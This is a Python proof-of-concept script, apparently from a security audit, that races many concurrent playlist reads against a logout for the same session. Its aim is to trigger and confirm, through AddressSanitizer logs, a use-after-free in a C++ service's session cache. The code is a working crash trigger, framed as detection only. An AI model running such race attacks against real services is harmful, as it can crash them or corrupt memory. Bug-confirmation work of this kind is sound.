#!/usr/bin/env python3
"""v2 Front PoC: use-after-free in the session cache
(services/front/session_cache.hpp + main.cpp's get_session_uid).

`get_session_uid` looks up a raw `SessionEntry*` in the cache, then (v2+
only) awaits a real network round-trip (`refresh_session_async`, which
keeps the server-side session alive) before reading `entry->user_id`. If
a concurrent `/logout` for the same token runs in that window, it
erases (and frees, via `unique_ptr`) that exact `SessionEntry` --
leaving `entry` dangling for the read that follows the await.

This races many concurrent `GET /playlists` calls (cache-hit path)
against a `/logout` for the same session, repeatedly, until the window
is hit. Run against a build with `-DFRONT_SANITIZE=ON` (AddressSanitizer)
so the UAF read aborts the process with a clear, unambiguous report
instead of silently reading still-valid-looking freed memory -- this is
intentionally a detector-based PoC, not a weaponized exploit (see the
project's agreed PoC scope).

Usage:
    v2_uaf_session_cache.py --base-url http://127.0.0.1:8090 \
        --log-file /path/to/front_asan.log [--rounds 200] [--concurrency 40]
"""
import argparse
import random
import string
import sys
import threading
import time

import requests


def rand_user():
    s = "".join(random.choices(string.ascii_lowercase + string.digits, k=10))
    return f"race_{s}", f"pw_{s}"


def login(base_url, username, password):
    s = requests.Session()
    r = s.post(f"{base_url}/register", json={"username": username, "password": password}, timeout=10)
    r.raise_for_status()
    r = s.post(f"{base_url}/login", json={"username": username, "password": password}, timeout=10)
    r.raise_for_status()
    token = s.cookies.get("session")
    return s, token


def fire_round(base_url, token, concurrency, timeout=5):
    """Many concurrent cache-hit reads racing one logout for the same token."""
    jar = requests.cookies.RequestsCookieJar()
    jar.set("session", token)

    def get_playlists():
        try:
            requests.get(f"{base_url}/playlists", cookies=jar, timeout=timeout)
        except requests.RequestException:
            pass

    def do_logout():
        try:
            requests.post(f"{base_url}/logout", cookies=jar, timeout=timeout)
        except requests.RequestException:
            pass

    threads = [threading.Thread(target=get_playlists) for _ in range(concurrency)]
    threads.append(threading.Thread(target=do_logout))
    random.shuffle(threads)
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=timeout + 1)


def front_is_up(base_url):
    try:
        requests.get(f"{base_url}/", timeout=2)
        return True
    except requests.RequestException:
        return False


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", default="http://127.0.0.1:8090")
    ap.add_argument("--log-file", required=True, help="front's stdout/stderr log (where ASan reports go)")
    ap.add_argument("--rounds", type=int, default=300)
    ap.add_argument("--concurrency", type=int, default=40)
    args = ap.parse_args()

    for i in range(args.rounds):
        username, password = rand_user()
        try:
            _, token = login(args.base_url, username, password)
        except requests.RequestException as e:
            print(f"[-] front appears to be down after {i} rounds (login failed: {e})", file=sys.stderr)
            break
        if not token:
            continue

        fire_round(args.base_url, token, args.concurrency)

        if not front_is_up(args.base_url):
            print(f"[+] front crashed after {i + 1} rounds -- checking for an ASan report")
            break
    else:
        print(f"[-] no crash after {args.rounds} rounds (race window not hit -- try more rounds/concurrency)",
              file=sys.stderr)
        return 1

    time.sleep(0.5)
    with open(args.log_file) as f:
        log = f.read()
    if "AddressSanitizer: heap-use-after-free" in log:
        idx = log.index("AddressSanitizer: heap-use-after-free")
        print("[+] confirmed heap-use-after-free:")
        print(log[max(0, idx - 200): idx + 600])
        return 0

    print("[-] front went down but no heap-use-after-free report found in the log", file=sys.stderr)
    print(log[-2000:], file=sys.stderr)
    return 1


if __name__ == "__main__":
    sys.exit(main())
